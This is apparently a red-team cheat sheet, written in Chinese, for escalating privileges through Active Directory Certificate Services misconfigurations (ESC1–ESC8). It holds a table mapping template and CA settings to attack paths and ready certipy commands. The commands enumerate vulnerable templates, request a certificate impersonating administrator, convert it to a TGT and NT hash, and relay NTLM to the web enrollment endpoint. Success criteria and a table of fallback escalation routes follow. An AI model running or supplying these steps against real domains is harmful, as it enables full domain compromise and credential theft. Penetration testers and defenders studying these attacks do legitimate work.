## 决策表

| 模板属性 | 对应 ESC | 前提 |
| --- | --- | --- |
| 允许申请人指定 SAN（UPN/DNS） | ESC1 | 低权账号可注册 |
| 无需审批即可注册 | ESC1/ESC3 | 模板 `Enroll` 权限对 `Domain Users` 开放 |
| 允许注册代理 | ESC3 | 可拿"证书请求代理"证书 |
| 模板 ACL 可写 | ESC4 | 对模板对象有写权限 |
| CA 允许 `EDITF_ATTRIBUTESUBJECTALTNAME2` | ESC6 | CA 配置可读 |
| NTLM 可中继到 HTTP 注册端点 | ESC8 | Web 注册服务开放 |
| CA 私钥可导出/可访问 | ESC7 | `ManageCA` / `ManageCertificates` |
| 任意用户可请求任意模板 | ESC2 | 模板 `Any Purpose` |

## 最小可执行串

```bash
# 枚举 CA 与模板
certipy find -u USER@DOMAIN -p PASSWORD -dc-ip DC -vulnerable -stdout

# ESC1：指定 SAN 申请证书
certipy req -u USER@DOMAIN -p PASSWORD -ca CA -template TEMPLATE -upn administrator@DOMAIN -dc-ip DC

# 用证书取 TGT / NT hash
certipy auth -pfx administrator.pfx -dc-ip DC

# ESC8：中继到 Web 注册
certipy relay -target http://CA/certsrv/certfnsh.asp -ca CA -template DomainController
```

## 判据

- ESC1 `hit`：申请到的证书里 SAN 是目标账号，`certipy auth` 能取到该账号的 TGT
- `unverified`：模板枚举到但无注册权限 —— 记录模板名与 ACL
- 证书链校验/吊销检查可能导致取票失败，先看 `certipy auth` 的错误码
- 时间同步：Kerberos 依赖时间差 ≤ 5 分钟

## 失败分支

| 现象 | 下一步 |
| --- | --- |
| 模板不可见 | 用 `-vulnerable` 只列漏洞模板；再全量枚举比对 |
| 申请被审批拦 | 找审批人账号或 ESC3 代理链 |
| 取票报 `KDC_ERR_PADATA_TYPE_NOSUPP` | 证书缺 Smart Card Logon EKU，换模板 |
| Web 端点关闭 | 转 ESC4（改模板 ACL）或 ESC6 |
